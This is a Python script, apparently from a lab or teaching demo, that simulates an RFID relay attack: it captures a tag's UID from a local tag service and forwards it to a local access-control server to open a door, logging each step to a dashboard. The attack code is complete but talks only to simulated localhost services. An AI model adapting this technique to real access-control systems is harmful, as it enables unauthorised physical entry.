#!/usr/bin/env python3
"""Relay Attack — proxy giữa tag thật và reader mục tiêu"""

import socket, json, time, requests
from colorama import Fore, init
init(autoreset=True)

DASHBOARD = 'http://localhost:8080/api/log'

def log_dashboard(proto, msg, cls):
    try:
        requests.post(DASHBOARD, json={
            't': time.strftime('%H:%M:%S'),
            'proto': proto, 'msg': msg, 'cls': cls
        }, timeout=0.5)
    except:
        pass

def relay_attack():
    log_dashboard('SYSTEM', '[ATTACK START] Relay Attack — Location A → Location B', 'ATTACK')

    print(f'{Fore.RED}[RELAY] Step 1: Query tag at location A (near victim)')
    log_dashboard('RFID', '[RELAY] Step 1 — querying tag at Location A', 'ATTACK')

    # Proxy-Tag kết nối thẻ hợp lệ
    s_tag = socket.socket(); s_tag.settimeout(2)
    s_tag.connect(('127.0.0.1', 6001))
    s_tag.send(json.dumps({'cmd': 'QUERY'}).encode())
    tag_resp = json.loads(s_tag.recv(512).decode())
    s_tag.close()

    uid = tag_resp.get('uid', '')
    print(f'{Fore.RED}[RELAY] Captured UID from tag: {uid}')
    log_dashboard('RFID',
        f'[RELAY] UID captured at Location A: {uid}',
        'ATTACK')

    print(f'{Fore.RED}[RELAY] Step 2: Relay UID to AC Server at location B (door)')
    log_dashboard('RFID',
        f'[RELAY] Step 2 — forwarding UID={uid} to AC Server at Location B',
        'ATTACK')

    # Proxy-Reader chuyển tiếp đến Access Control Server
    s_ac = socket.socket(); s_ac.settimeout(2)
    s_ac.connect(('127.0.0.1', 7001))
    s_ac.send(json.dumps({'cmd': 'AUTH', 'uid': uid, 'timestamp': time.time()}).encode())
    ac_resp = json.loads(s_ac.recv(512).decode())
    s_ac.close()

    print(f'{Fore.GREEN}[RELAY] AC Response: {ac_resp}')
    print(f'{Fore.RED}[RELAY] Door at LOCATION B opened using card at LOCATION A!')

    # ── Log kết quả ──
    status = ac_resp.get('status', '?')
    if status == 'GRANTED':
        log_dashboard('RFID',
            f'[RELAY SUCCESS] GRANTED uid={uid} — door opened at Location B without physical card!',
            'ATTACK')
    else:
        log_dashboard('RFID',
            f'[RELAY FAILED] {status} uid={uid}',
            'DENIED')

relay_attack()